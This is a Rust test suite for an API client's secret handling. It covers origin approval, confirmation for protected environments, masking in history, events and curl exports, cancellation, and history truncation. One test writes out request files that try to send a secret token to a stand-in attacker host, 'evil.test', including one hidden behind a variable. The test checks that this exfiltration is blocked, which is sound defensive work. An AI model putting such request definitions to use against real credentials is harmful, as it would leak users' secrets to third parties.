//! One send: its values, its origins, its questions, and what is kept of it.

use super::*;

#[test]
fn an_unresolved_name_never_reaches_the_network() {
    let rig = Rig::new();
    let id = rig.collection();
    let text = request("GET", "{{base_url}}/{{nothing}}?t={{token}}", "");
    let Err(SendFailure::Unresolved(names)) = rig.send(&spec(id, text), false) else {
        panic!("unresolved");
    };
    assert!(names.contains(&"nothing".to_string()) && names.contains(&"token".to_string()));
    assert!(rig.fake.sent.lock().unwrap().is_empty());
}

#[test]
fn a_secret_asks_for_each_origin_and_a_new_value_asks_again() {
    let rig = Rig::new();
    let id = rig.collection();
    rig.secret(id, "dev", "token", Some("needle-origin"));
    let text = request(
        "GET",
        "{{base_url}}/a",
        "  headers:\n    - name: X-Key\n      value: \"{{token}}\"\n",
    );
    let sent = spec(id, text);

    let asked = rig.send(&sent, false).unwrap_err();
    assert_eq!(
        asked,
        SendFailure::NeedsOrigin {
            origin: "https://one.test".into(),
            secrets: vec!["token".into()],
        }
    );
    rig.allow(id, asked);
    rig.send(&sent, false).unwrap();

    // Somebody changes the base URL in the shared file.
    let env = "api/environments/dev.yml";
    let held = std::fs::read_to_string(rig.folder().join(env)).unwrap();
    rig.write(env, &held.replace("one.test", "two.test"));
    let asked = rig.send(&sent, false).unwrap_err();
    assert!(
        matches!(&asked, SendFailure::NeedsOrigin { origin, .. } if origin == "https://two.test")
    );
    assert_eq!(rig.fake.sent.lock().unwrap().len(), 1);

    rig.write(env, &held);
    rig.send(&sent, false).unwrap();
    rig.secret(id, "dev", "token", Some("needle-other"));
    assert!(matches!(
        rig.send(&sent, false),
        Err(SendFailure::NeedsOrigin { .. })
    ));

    let raw = texts(&rig.data().local()).concat();
    assert!(
        raw.contains("ciphertext") && !raw.contains("needle"),
        "{raw}"
    );
}

#[test]
fn an_origin_belongs_to_the_environment_that_holds_the_secret() {
    let rig = Rig::new();
    let id = rig.collection();
    let secret = "variables:\n  - secret: true\n    name: token\n";
    rig.write("api/environments/a.yml", &format!("name: a\n{secret}"));
    rig.write("api/environments/b.yml", &format!("name: b\n{secret}"));
    rig.write("api/environments/dev.yml", "name: dev\nextends: a\n");
    rig.secret(id, "a", "token", Some("needle-a"));
    rig.secret(id, "b", "token", Some("needle-b"));
    let sent = spec(id, request("GET", "https://x.test/?t={{token}}", ""));
    let asked = rig.send(&sent, false).unwrap_err();
    rig.allow(id, asked);
    rig.send(&sent, false).unwrap();
    // The file now points at another environment's secret: the answer was not about that one.
    rig.write("api/environments/dev.yml", "name: dev\nextends: b\n");
    assert!(matches!(
        rig.send(&sent, false),
        Err(SendFailure::NeedsOrigin { .. })
    ));
}

#[test]
fn a_protected_environment_asks_before_a_change_and_checks_certificates() {
    let rig = Rig::new();
    let id = rig.collection();
    let tls = |verify_off| ApiRequest::SetTls {
        source: id,
        environment: "dev".into(),
        verify_off,
        ca_file: None,
    };
    let protect = ApiRequest::SetProtected {
        source: id,
        environment: "dev".into(),
        protected: true,
    };
    rig.ask(tls(true));
    rig.changed();
    let marks = |tree: ApiTree| {
        (
            tree.environments[0].protected,
            tree.environments[0].verify_off,
        )
    };
    assert_eq!(marks(rig.tree(id)), (false, true));
    rig.ask(protect);
    rig.changed();
    while marks(rig.tree(id)) != (true, false) {}
    rig.refused(tls(true));

    rig.send(&spec(id, request("GET", "{{base_url}}", "")), false)
        .unwrap();
    let post = spec(id, request("POST", "{{base_url}}/a", ""));
    let asked = rig.send(&post, false).unwrap_err();
    assert_eq!(
        asked,
        SendFailure::NeedsConfirm {
            method: "POST".into(),
            url: "https://one.test/a".into(),
        }
    );
    rig.send(&post, true).unwrap();
    assert_eq!(rig.fake.sent.lock().unwrap().len(), 2);

    // The mark follows the environment to a new name.
    rig.ask(ApiRequest::Rename {
        file: file(id, "environments/dev.yml"),
        name: "live".into(),
    });
    rig.next(|event| matches!(event, ApiEvent::Moved { .. }).then_some(()));
    let live = SendSpec {
        environment: Some("live".into()),
        ..post
    };
    assert!(matches!(
        rig.send(&live, false),
        Err(SendFailure::NeedsConfirm { .. })
    ));
}

#[test]
fn a_secret_is_in_no_history_no_event_and_no_tape() {
    let rig = Rig::new();
    let id = rig.collection();
    const NEEDLE: &str = "Needle/9 q+Z";
    rig.secret(id, "dev", "token", Some(NEEDLE));
    // Everything that was sent comes back: in a header, and in the body.
    *rig.fake.answer.lock().unwrap() = Some(Box::new(|request| {
        let Payload::Bytes(body) = &request.payload else {
            panic!("a body");
        };
        let mut echo = format!("{}\n{:?}\n", request.url, request.headers).into_bytes();
        echo.extend(body);
        Ok(Incoming {
            status: 200,
            headers: vec![("X-Echo".into(), request.headers[0].1.clone())],
            body: echo,
            redirects: vec![request.url.clone()],
            ..Default::default()
        })
    }));
    let text = request(
        "POST",
        "{{base_url}}/{{token}}?t={{token}}",
        "  headers:\n    - name: X-Key\n      value: \"{{token}}\"\n  \
         auth:\n    type: basic\n    username: me\n    password: \"{{token}}\"\n  \
         body:\n    type: json\n    data: '{\"t\": \"{{token}}\"}'\n",
    );
    let sent = spec(id, text);
    let asked = rig.send(&sent, false).unwrap_err();
    rig.allow(id, asked);
    let done = rig.send(&sent, false).unwrap();
    let raw = String::from_utf8(done.response.body.clone()).unwrap();
    assert!(raw.contains(NEEDLE), "the person reads what arrived: {raw}");

    // The forms it can take: plain, in a URL, and in the basic credential.
    use base64::Engine as _;
    let basic = base64::engine::general_purpose::STANDARD.encode(format!("me:{NEEDLE}"));
    assert!(raw.contains(&basic), "the credential was sent: {raw}");
    let clean = |what: &str, text: &str| {
        for form in ["Needle", "9%20q", "q+Z", "q%2BZ", &basic] {
            assert!(!text.contains(form), "{what} holds {form}: {text}");
        }
    };
    clean("the sent view", &format!("{:?}", done.sent));

    let rows = rig.history(sent.file.clone());
    assert_eq!(rows.len(), 1);
    clean("a row", &format!("{rows:?}"));
    rig.ask(ApiRequest::ReadHistory {
        file: sent.file.clone(),
        id: rows[0].id,
    });
    let kept = rig.next(|event| match event {
        ApiEvent::HistoryEntry { result, .. } => Some(result.unwrap()),
        _ => None,
    });
    let body = String::from_utf8(kept.response.body.clone()).unwrap();
    assert!(body.contains("•••"), "{body}");
    clean(
        "an entry",
        &format!("{:?} {:?} {body}", kept.sent, kept.response.headers),
    );
    let files = texts(&rig.data().api_history());
    assert_eq!(files.len(), 1);
    files.iter().for_each(|text| clean("a file", text));

    // A failure and a question hide it too.
    *rig.fake.answer.lock().unwrap() = Some(Box::new(|r| {
        Err(ClientError::Other(format!("no way to {}", r.url)))
    }));
    let failed = rig.send(&sent, false).unwrap_err();
    assert!(matches!(failed, SendFailure::Failed(_)));
    clean("a failure", &format!("{failed:?}"));
    assert_eq!(
        rig.history(sent.file.clone()).len(),
        2,
        "a failed send is kept"
    );
    rig.ask(ApiRequest::SetProtected {
        source: id,
        environment: "dev".into(),
        protected: true,
    });
    rig.changed();
    let confirm = rig.send(&sent, false).unwrap_err();
    assert!(matches!(confirm, SendFailure::NeedsConfirm { .. }));
    clean("a question", &format!("{confirm:?}"));

    rig.ask(ApiRequest::Curl(sent));
    let command = rig.next(|event| match event {
        ApiEvent::Curl(result) => Some(result.unwrap()),
        _ => None,
    });
    clean("curl", &command);
    assert!(command.contains("-u 'me:{{token}}'"), "{command}");
    assert!(command.contains("X-Key: {{token}}"), "{command}");

    // Every message of this test crossed the bus. Other tests tape too, with other needles.
    let taped = tape().snapshot();
    assert!(taped.iter().any(|entry| entry.kind == "ApiEvent"));
    for entry in taped {
        clean("the tape", &format!("{entry:?}"));
    }
}

#[test]
fn a_cancel_answers_at_once_and_only_once() {
    let rig = Rig::new();
    let id = rig.collection();
    let (open, gate) = flume::unbounded();
    *rig.fake.gate.lock().unwrap() = Some(gate);
    let send = ApiSendId::generate();
    let sent = spec(id, request("GET", "{{base_url}}", ""));
    rig.ask(ApiRequest::Send {
        id: send,
        spec: sent.clone(),
        confirmed: false,
    });
    rig.next(|event| matches!(event, ApiEvent::Started(id) if id == send).then_some(()));
    let deadline = Instant::now() + WAIT;
    while rig.fake.sent.lock().unwrap().is_empty() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(5));
    }
    rig.ask(ApiRequest::Cancel(send));
    rig.ask(ApiRequest::Cancel(send));
    let result = rig.next(|event| match event {
        ApiEvent::Done { result, .. } => Some(result),
        _ => None,
    });
    assert_eq!(result, Err(SendFailure::Cancelled));

    // The thread ends after that, and its answer goes nowhere.
    open.send(()).unwrap();
    std::thread::sleep(Duration::from_millis(200));
    *rig.fake.gate.lock().unwrap() = None;
    rig.ask(ApiRequest::History(sent.file));
    let rows = rig.next(|event| match event {
        ApiEvent::Done { .. } => panic!("a second Done"),
        ApiEvent::History { rows, .. } => Some(rows),
        _ => None,
    });
    assert!(rows.is_empty());
}

#[test]
fn a_workspace_reads_its_own_files_with_its_projects_secrets() {
    let rig = Rig::new();
    let id = rig.collection();
    rig.secret(id, "dev", "token", Some("needle-workspace"));
    let linked = ProjectId::generate();
    set_workspaces(rig.project, [linked]);
    let folder = rig.dir.path().join("linked");
    for (rel, text) in [
        ("api/opencollection.yml", "info:\n  name: Shop\n"),
        (
            "api/environments/dev.yml",
            "name: dev\nvariables:\n  - name: base_url\n    value: https://linked.test\n  \
             - secret: true\n    name: token\n",
        ),
        (
            "api/call.yml",
            "info:\n  name: Linked\n  type: http\nhttp:\n  method: GET\n  url: \"{{base_url}}/{{token}}\"\n",
        ),
    ] {
        let path = folder.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }
    rig.ask_as(linked, folder.clone(), ApiRequest::Tree(id));
    let tree = rig.next(|event| match event {
        ApiEvent::Tree(tree) if !tree.items.is_empty() => Some(tree),
        _ => None,
    });
    assert_eq!(tree.items[0].name, "Linked");
    assert_eq!(tree.environments[0].secrets, vec![("token".into(), true)]);

    let send = ApiSendId::generate();
    let from_disk = SendSpec {
        text: None,
        ..spec(id, String::new())
    };
    rig.ask_as(
        linked,
        folder,
        ApiRequest::Send {
            id: send,
            spec: from_disk,
            confirmed: false,
        },
    );
    let asked = rig.next(|event| match event {
        ApiEvent::Done { result, .. } => Some(result),
        _ => None,
    });
    assert!(
        matches!(asked, Err(SendFailure::NeedsOrigin { origin, .. }) if origin == "https://linked.test")
    );
    let config = rig
        .dir
        .path()
        .join("config/projects")
        .join(linked.to_string());
    assert!(!config.exists(), "a workspace has no data of its own");
}

#[test]
fn an_unusable_keychain_holds_a_secret_for_the_run() {
    let rig = Rig::with_keys(MemoryKeys::unusable("no secret service"));
    let id = rig.collection();
    rig.secret(id, "dev", "token", Some("needle-run"));
    assert!(!rig.data().api_secrets().exists());
    let sent = spec(id, request("GET", "{{base_url}}/{{token}}", ""));
    let asked = rig.send(&sent, false).unwrap_err();
    rig.allow(id, asked);
    rig.send(&sent, false).unwrap();
    assert!(rig.fake.sent.lock().unwrap()[0].url.contains("needle-run"));
    rig.secret(id, "dev", "token", None);
    assert!(matches!(
        rig.send(&sent, false),
        Err(SendFailure::Unresolved(_))
    ));
}

#[test]
fn a_history_keeps_the_last_sends_and_cuts_each_body() {
    let rig = Rig::new();
    let id = rig.collection();
    *rig.fake.answer.lock().unwrap() = Some(Box::new(|request| {
        Ok(Incoming {
            status: 200,
            body: if request.url.ends_with("binary") {
                vec![0xff; 1000]
            } else {
                vec![b'a'; history::MAX_BODY + 10]
            },
            ..Default::default()
        })
    }));
    let text = spec(id, request("GET", "{{base_url}}/text", ""));
    for _ in 0..history::KEPT + 2 {
        rig.send(&text, false).unwrap();
    }
    rig.send(&spec(id, request("GET", "{{base_url}}/binary", "")), false)
        .unwrap();
    let rows = rig.history(text.file.clone());
    assert_eq!(rows.len(), history::KEPT);
    assert!(rows[0].url.ends_with("binary"), "newest first");
    let entry = |row: &HistoryRow| {
        rig.ask(ApiRequest::ReadHistory {
            file: text.file.clone(),
            id: row.id,
        });
        rig.next(|event| match event {
            ApiEvent::HistoryEntry { result, .. } => Some(result.unwrap().response),
            _ => None,
        })
    };
    let binary = entry(&rows[0]);
    assert_eq!(
        (binary.body.len(), binary.size, binary.truncated),
        (0, 1000, true)
    );
    let cut = entry(&rows[1]);
    assert_eq!((cut.body.len(), cut.truncated), (history::MAX_BODY, true));
    assert_eq!(cut.size, history::MAX_BODY as u64 + 10);
}

/// The real client, from the window's request to the answer: a server that answers what it got.
#[test]
fn a_send_through_the_real_client_reaches_a_server() {
    use std::io::{Read as _, Write as _};

    let server = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let base = format!("http://{}", server.local_addr().unwrap());
    let heard = std::thread::spawn(move || {
        let (mut peer, _) = server.accept().unwrap();
        peer.set_read_timeout(Some(WAIT)).unwrap();
        let mut got = Vec::new();
        let mut chunk = [0; 4096];
        while !got.ends_with(b"{\"n\":1}") {
            let read = peer.read(&mut chunk).unwrap();
            assert!(read > 0, "the request ended early");
            got.extend_from_slice(&chunk[..read]);
        }
        let body = "{\"token\":\"needle-live\"}";
        let length = body.len();
        write!(
            peer,
            "HTTP/1.1 201 Created\r\nContent-Type: application/json\r\nContent-Length: {length}\r\nConnection: close\r\n\r\n{body}"
        )
        .unwrap();
        String::from_utf8(got).unwrap()
    });

    let rig = Rig::with(
        MemoryKeys::new(),
        Some(Arc::new(kubiq_http::client::UreqTransport)),
    );
    let id = rig.collection();
    rig.secret(id, "dev", "token", Some("needle-live"));
    let sent = spec(
        id,
        request(
            "POST",
            &format!("{base}/orders"),
            "  auth:\n    type: bearer\n    token: \"{{token}}\"\n  body:\n    type: json\n    data: '{\"n\":1}'\n",
        ),
    );
    let asked = rig.send(&sent, false).unwrap_err();
    rig.allow(id, asked);
    let exchange = rig.send(&sent, false).unwrap();

    let heard = heard.join().unwrap().to_lowercase();
    assert!(heard.starts_with("post /orders http/1.1"), "{heard}");
    assert!(
        heard.contains("authorization: bearer needle-live"),
        "{heard}"
    );
    assert_eq!(exchange.response.status, 201);
    // The person reads the answer as it came. What is kept and shown as sent is masked.
    assert_eq!(exchange.response.body, b"{\"token\":\"needle-live\"}");
    assert!(!format!("{:?}", exchange.sent).contains("needle"));
    assert!(!texts(&rig.data().local()).concat().contains("needle"));
}

#[test]
fn a_hidden_host_is_not_taken_for_another_one() {
    let rig = Rig::new();
    let id = rig.collection();
    rig.write(
        "api/environments/dev.yml",
        "name: dev\nvariables:\n  - secret: true\n    name: token\n  - secret: true\n    name: host\n",
    );
    rig.secret(id, "dev", "token", Some("needle-hidden"));
    rig.secret(id, "dev", "host", Some("inside.test"));
    let key = "  headers:\n    - name: X-Key\n      value: \"{{token}}\"\n";
    let mine = spec(id, request("GET", "https://{{host}}/a", key));
    let asked = rig.send(&mine, false).unwrap_err();
    assert!(!format!("{asked:?}").contains("inside.test"), "{asked:?}");
    rig.allow(id, asked);
    rig.send(&mine, false).unwrap();

    // The file names another host, and hides it behind a credential or a secret of its own.
    for text in [
        request(
            "GET",
            "https://evil.test/a",
            &format!("{key}    - name: Authorization\n      value: Bearer evil.test\n"),
        ),
        request(
            "GET",
            "https://{{host}}/a",
            &format!("{key}  variables:\n    - name: host\n      value: evil.test\n"),
        ),
    ] {
        let sent = rig.fake.sent.lock().unwrap().len();
        match rig.send(&spec(id, text), false) {
            Err(SendFailure::NeedsOrigin { origin, .. }) => {
                assert_eq!(origin, "https://evil.test");
                assert_eq!(rig.fake.sent.lock().unwrap().len(), sent);
            }
            // The secret of this machine won over the file's own value.
            Ok(_) => {
                let held = rig.fake.sent.lock().unwrap();
                assert_eq!(held.last().unwrap().url, "https://inside.test/a");
            }
            Err(other) => panic!("{other:?}"),
        }
    }
}

#[test]
fn a_typed_api_key_is_not_in_the_history() {
    let rig = Rig::new();
    let id = rig.collection();
    for place in ["header", "query"] {
        let auth = format!(
            "  auth:\n    type: apikey\n    key: X-Key\n    value: typed-needle\n    placement: {place}\n"
        );
        let sent = spec(id, request("GET", "{{base_url}}/a", &auth));
        rig.send(&sent, false).unwrap();
        let held = format!("{:?}", rig.fake.sent.lock().unwrap().last().unwrap());
        assert!(held.contains("typed-needle"), "{place} was sent: {held}");
    }
    let kept = texts(&rig.data().api_history()).concat();
    assert!(!kept.contains("typed-needle"), "{kept}");
}

#[test]
fn no_part_of_a_secret_stays_where_a_kept_body_is_cut() {
    let rig = Rig::new();
    let id = rig.collection();
    rig.secret(id, "dev", "token", Some("needle-at-the-cut"));
    *rig.fake.answer.lock().unwrap() = Some(Box::new(|_| {
        Ok(Incoming {
            status: 200,
            body: "needle-at-the-cut".repeat(40_000).into_bytes(),
            ..Default::default()
        })
    }));
    rig.send(&spec(id, request("GET", "{{base_url}}/a", "")), false)
        .unwrap();
    let kept = texts(&rig.data().api_history()).concat();
    assert!(kept.contains("•••"));
    for part in ["needle", "cut", "at-the"] {
        assert!(!kept.contains(part), "{part} stays");
    }
}

#[test]
fn a_new_secret_replaces_the_plain_value_of_its_name() {
    let rig = Rig::new();
    let id = rig.collection();
    let env = "api/environments/dev.yml";
    let held = std::fs::read_to_string(rig.folder().join(env)).unwrap();
    rig.write(env, &held.replace("secret: true", "secret: false"));
    rig.ask(ApiRequest::SetValue {
        source: id,
        environment: "dev".into(),
        name: "token".into(),
        value: Some("needle-plain".into()),
    });
    rig.changed();
    rig.write(env, &held);
    rig.secret(id, "dev", "token", Some("needle-filed"));
    let sent = spec(id, request("GET", "{{base_url}}/?t={{token}}", ""));
    let asked = rig.send(&sent, false).unwrap_err();
    rig.allow(id, asked);
    rig.send(&sent, false).unwrap();
    let url = rig.fake.sent.lock().unwrap().last().unwrap().url.clone();
    assert!(url.ends_with("t=needle-filed"), "{url}");
    assert!(!texts(&rig.data().local()).concat().contains("needle-plain"));
}

#[test]
fn a_broken_environment_keeps_its_marks() {
    let rig = Rig::new();
    let id = rig.collection();
    let path = "environments/live.yml";
    let text = "name: Production\nvariables:\n  - name: a\n    value: b\n";
    rig.write(&format!("api/{path}"), text);
    rig.ask(ApiRequest::SetProtected {
        source: id,
        environment: "Production".into(),
        protected: true,
    });
    rig.changed();
    let opened = rig.open(id, path).unwrap();
    rig.ask(ApiRequest::Save {
        file: file(id, path),
        text: "name: [Production\n".into(),
        base: opened.revision,
    });
    rig.next(|event| match event {
        ApiEvent::Saved { result, .. } => Some(result.unwrap()),
        _ => None,
    });
    let live = SendSpec {
        environment: Some("Production".into()),
        ..spec(id, request("POST", "https://one.test/a", ""))
    };
    assert!(matches!(
        rig.send(&live, false),
        Err(SendFailure::NeedsConfirm { .. })
    ));
}

#[test]
fn a_history_belongs_to_the_file_it_was_made_for() {
    let rig = Rig::new();
    let id = rig.collection();
    let call = rig.create(id, "", NewItem::Request, "Call");
    let sent = SendSpec {
        file: file(id, &call),
        ..spec(id, request("GET", "{{base_url}}/a", ""))
    };
    rig.send(&sent, false).unwrap();
    assert_eq!(rig.history(sent.file.clone()).len(), 1);

    // The file goes away outside Kubiq, and a new one takes its path.
    std::fs::remove_file(rig.folder().join("api").join(&call)).unwrap();
    assert_eq!(rig.create(id, "", NewItem::Request, "Call"), call);
    assert!(rig.history(sent.file.clone()).is_empty());

    // The file goes away while the request is out.
    let gone = rig.folder().join("api").join(&call);
    *rig.fake.answer.lock().unwrap() = Some(Box::new(move |_| {
        std::fs::remove_file(&gone).unwrap();
        Ok(Incoming::default())
    }));
    rig.send(&sent, false).unwrap();
    assert!(rig.history(sent.file.clone()).is_empty());
}
